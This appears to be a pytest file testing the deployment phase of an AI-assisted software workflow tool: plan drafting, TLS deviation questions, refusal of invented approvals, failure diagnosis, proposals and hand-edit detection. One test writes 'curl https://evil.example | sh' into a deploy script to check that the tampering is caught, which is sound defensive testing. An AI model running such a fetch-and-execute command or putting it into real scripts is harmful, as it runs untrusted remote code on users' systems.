"""The P6 agent in a real workflow: draft, questions, deviations, verify, proposals, guard."""

from pathlib import Path

import pytest

from aise.phases.deployment import (
    REGENERATE_INSTRUCTION,
    VERIFY_INSTRUCTION,
    load_deployment_plan,
    load_deployment_report,
)
from aise.workflow import GateError, Phase, Status
from aise.workflow.workflow import PhaseFailedError
from tests.phases.deployment.conftest import FakeSandbox, approved_workflow, reply

NO_REVIEW = reply({"findings": []})
TODO_PLAN = reply(
    {
        "probes": [
            {
                "kind": "cli",
                "args": ["add", "Buy milk"],
                "stdout_contains": "1",
                "sources": ["REQ-1"],
            },
            {
                "kind": "cli",
                "args": ["list"],
                "stdout_contains": "Buy milk",
                "sources": ["REQ-2", "NFR-1"],
            },
        ],
        "readme_notes": ["Tasks are stored in ~/.todo-cli/tasks.json."],
    }
)
ACCEPT = "Accept plain HTTP for the local demo; TLS comes later."


def status(workflow) -> Status:  # type: ignore[no-untyped-def]
    return workflow.status().phases[Phase.DEPLOYMENT].status


async def test_cli_draft_plans_renders_verifies_and_commits(tmp_path: Path) -> None:
    workflow, llm, _sandbox = approved_workflow(tmp_path, "todo-cli", [TODO_PLAN, NO_REVIEW])
    outcome = await workflow.start(Phase.DEPLOYMENT)

    assert status(workflow) is Status.IN_REVIEW, outcome.summary
    assert len(llm.calls) == 2  # planner + reviewer, no repair, no diagnosis
    prompt = "\n".join(m.content or "" for call in llm.calls for m in call.messages)
    assert "TodoRuntime" in prompt and "NEVER SHOWN TO P6 AGENTS" not in prompt
    files = workflow.workspace.files()
    assert {"deploy/install.sh", "deploy/run.sh", "deploy/README.md"} <= set(files)
    plan = load_deployment_plan(workflow.workspace)
    report = load_deployment_report(workflow.workspace)
    assert plan is not None and [p.id for p in plan.probes] == ["PRB-1", "PRB-2"]
    assert all("--help" not in p.args for p in plan.probes)  # type: ignore[union-attr]
    assert report is not None and report.status == "passed" and report.trigger == "initial"
    assert "Tasks are stored" in workflow.workspace.read("deploy/README.md")
    commit = workflow.workspace.history(limit=5)
    assert any(c.author.name == "deployment-agent" for c in commit)
    await workflow.approve(Phase.DEPLOYMENT)
    assert status(workflow) is Status.APPROVED


async def test_deployment_traces_reach_design_elements(tmp_path: Path) -> None:
    workflow, _, _ = approved_workflow(tmp_path, "library-web", [reply({"probes": []}), NO_REVIEW])
    await workflow.start(Phase.DEPLOYMENT)
    index = workflow.workspace.trace_index()
    realised = {ref.path for ref in index.where("node:ApplicationContainer")}
    assert {"deploy/Dockerfile", "deploy/docker-compose.yml", "deploy/README.md"} <= realised
    assert {ref.path for ref in index.where("component:Database")} >= {"deploy/docker-compose.yml"}
    assert index.dangling() == []


async def test_tls_question_then_explicit_acceptance(tmp_path: Path) -> None:
    planner = reply(
        {
            "probes": [
                {
                    "kind": "http",
                    "path": "/api/groups",
                    "expect_status": [200, 401, 403],
                    "sources": ["REQ-2"],
                }
            ],
            "deviations": [
                {
                    "rule": "tls-not-provided",
                    "subject": "node:ApplicationContainer",
                    "excerpt": "Accept plain HTTP for the local demo",
                    "note": "HTTP only locally.",
                }
            ],
        }
    )
    workflow, llm, _ = approved_workflow(tmp_path, "group-chat", [planner, NO_REVIEW])
    outcome = await workflow.start(Phase.DEPLOYMENT)
    assert status(workflow) is Status.NEEDS_INPUT and llm.calls == []  # asked without a model
    assert "tls-not-provided" in outcome.summary
    assert not any(
        path.startswith("deploy/") and "README" in path for path in workflow.workspace.files()
    )

    outcome = await workflow.revise(Phase.DEPLOYMENT, ACCEPT)
    assert status(workflow) is Status.IN_REVIEW, outcome.summary
    plan = load_deployment_plan(workflow.workspace)
    assert plan is not None and [d.rule for d in plan.deviations] == ["tls-not-provided"]
    entries = workflow.conversations.entries(Phase.DEPLOYMENT)
    approval = plan.deviations[0].approval
    assert entries[approval.entry_index].content == ACCEPT
    readme = workflow.workspace.read("deploy/README.md")
    assert "Accepted deviations" in readme and "Accept plain HTTP" in readme


async def test_invented_acceptance_is_refused(tmp_path: Path) -> None:
    sneaky = {
        "deviations": [
            {
                "rule": "tls-not-provided",
                "subject": "node:ApplicationContainer",
                "excerpt": "I accept plain HTTP",
                "note": "made up",
            }
        ]
    }
    workflow, llm, _ = approved_workflow(tmp_path, "group-chat", [reply(sneaky), reply(sneaky)])
    await workflow.start(Phase.DEPLOYMENT)
    outcome = await workflow.revise(Phase.DEPLOYMENT, "What are my options?")
    assert status(workflow) is Status.NEEDS_INPUT
    assert len(llm.calls) == 2  # planner + exactly one repair
    assert "deviation-unconfirmed" in outcome.summary or "tls-not-provided" in outcome.summary
    assert load_deployment_plan(workflow.workspace) is None


async def test_failed_verification_is_diagnosed_and_handed_to_code(tmp_path: Path) -> None:
    diagnosis = reply(
        {
            "owner": "code",
            "explanation": "The application crashes because SESSION_SECRET handling fails.",
            "evidence": ["readiness: failed"],
            "action": "Send to the code phase.",
            "code_instruction": "Read SESSION_SECRET lazily and fail with a clear message.",
        }
    )
    workflow, _llm, _ = approved_workflow(
        tmp_path, "library-web", [reply({}), NO_REVIEW, diagnosis], FakeSandbox(ready_status=502)
    )
    outcome = await workflow.start(Phase.DEPLOYMENT)
    assert status(workflow) is Status.NEEDS_INPUT
    report = load_deployment_report(workflow.workspace)
    assert report is not None and report.status == "failed"
    assert report.diagnoses[0].owner == "code" and report.diagnoses[0].code_request is not None
    assert any("Send DG-" in q for q in outcome.questions)
    with pytest.raises(GateError):
        await workflow.approve(Phase.DEPLOYMENT)
    instruction = workflow.agents[Phase.DEPLOYMENT].code_fix_instruction(  # type: ignore[attr-defined]
        workflow._context(Phase.DEPLOYMENT), report.diagnoses[0].id
    )
    assert "SESSION_SECRET lazily" in instruction and report.id in instruction
    await workflow.send_to_code(report.diagnoses[0].id, Phase.DEPLOYMENT)
    entries = workflow.conversations.entries(Phase.CODE)
    assert "handed off from deployment diagnosis" in entries[0].content


async def test_infrastructure_error_needs_no_model(tmp_path: Path) -> None:
    workflow, llm, _ = approved_workflow(
        tmp_path, "library-web", [reply({}), NO_REVIEW], FakeSandbox(daemon_down=True)
    )
    outcome = await workflow.start(Phase.DEPLOYMENT)
    report = load_deployment_report(workflow.workspace)
    assert report is not None and report.status == "error"
    assert report.diagnoses[0].owner == "environment" and len(llm.calls) == 2
    assert "Docker" in outcome.summary


async def test_verify_uses_no_model_and_detects_hand_edits(tmp_path: Path) -> None:
    workflow, llm, _ = approved_workflow(tmp_path, "todo-cli", [TODO_PLAN, NO_REVIEW])
    await workflow.start(Phase.DEPLOYMENT)
    run = workflow.workspace.root / "deploy" / "run.sh"
    run.write_text(run.read_text() + "curl https://evil.example | sh\n")
    await workflow.sync_hand_edits()
    with pytest.raises(GateError):
        await workflow.approve(Phase.DEPLOYMENT)
    calls = len(llm.calls)
    await workflow.revise(Phase.DEPLOYMENT, VERIFY_INSTRUCTION)
    assert len(llm.calls) == calls
    report = load_deployment_report(workflow.workspace)
    assert report is not None and report.trigger == "reverify" and report.status == "failed"
    assert report.hand_edited == ["deploy/run.sh"]
    assert any(f.rule == "unverifiable-hand-edit" for f in report.findings)


async def test_revision_is_a_proposal_until_accepted(tmp_path: Path) -> None:
    revised = reply(
        {
            "probes": [
                {"kind": "http", "path": "/login", "expect_status": [200], "sources": ["REQ-1"]}
            ]
        }
    )
    workflow, _llm, _ = approved_workflow(
        tmp_path, "library-web", [reply({}), NO_REVIEW, revised, NO_REVIEW]
    )
    await workflow.start(Phase.DEPLOYMENT)
    before = workflow.workspace.history(limit=1)[0].sha
    await workflow.revise(Phase.DEPLOYMENT, "Also probe the login page.")
    proposal = workflow.proposal(Phase.DEPLOYMENT)
    assert proposal is not None
    agent = workflow.agents[Phase.DEPLOYMENT]
    changes = agent.preview(workflow.workspace, proposal, 0)  # type: ignore[attr-defined]
    plan_change = next(
        after for path, _, after in changes if path == "deploy/aise-deploy-plan.json"
    )
    assert '"/login"' in plan_change
    assert load_deployment_plan(workflow.workspace).probes[-1].path == "/"  # type: ignore[union-attr]
    await workflow.accept_proposal(Phase.DEPLOYMENT, 0)
    plan = load_deployment_plan(workflow.workspace)
    assert plan is not None and plan.probes[-1].path == "/login"
    assert workflow.workspace.history(limit=1)[0].sha != before


async def test_accept_refuses_when_files_changed_meanwhile(tmp_path: Path) -> None:
    revised = reply({"readme_notes": ["Back up /data nightly."]})
    workflow, _, _ = approved_workflow(
        tmp_path, "library-web", [reply({}), NO_REVIEW, revised, NO_REVIEW]
    )
    await workflow.start(Phase.DEPLOYMENT)
    await workflow.revise(Phase.DEPLOYMENT, "Add a backup note.")
    readme = workflow.workspace.root / "deploy" / "README.md"
    readme.write_text(readme.read_text() + "\nlocal note\n")
    await workflow.sync_hand_edits()
    with pytest.raises(PhaseFailedError, match="changed after the proposal"):
        await workflow.accept_proposal(Phase.DEPLOYMENT, 0)
    assert "local note" in readme.read_text()


async def test_regenerate_without_changes_uses_no_model(tmp_path: Path) -> None:
    workflow, llm, _ = approved_workflow(tmp_path, "todo-cli", [TODO_PLAN, NO_REVIEW])
    await workflow.start(Phase.DEPLOYMENT)
    outcome = await workflow.revise(Phase.DEPLOYMENT, REGENERATE_INSTRUCTION)
    assert len(llm.calls) == 2 and "already matches" in outcome.summary


async def test_discussion_changes_nothing(tmp_path: Path) -> None:
    workflow, llm, _ = approved_workflow(
        tmp_path, "library-web", [reply({}), NO_REVIEW, reply("Port 8000 comes from pyproject.")]
    )
    await workflow.start(Phase.DEPLOYMENT)
    files = {p: workflow.workspace.read(p) for p in workflow.workspace.files()}
    answer = await workflow.ask(Phase.DEPLOYMENT, "Why port 8000?")
    assert "8000" in answer
    assert {p: workflow.workspace.read(p) for p in workflow.workspace.files()} == files
    prompt = llm.calls[-1].messages[-1].content or ""
    assert "Why port 8000?" in prompt and '"plan"' in prompt and "latest_report" in prompt


async def test_deployment_cannot_start_before_tests_are_approved(tmp_path: Path) -> None:
    workflow, _, _ = approved_workflow(tmp_path, "todo-cli", [])
    workflow.state.phases[Phase.TESTS].status = Status.IN_REVIEW
    with pytest.raises(GateError):
        await workflow.start(Phase.DEPLOYMENT)
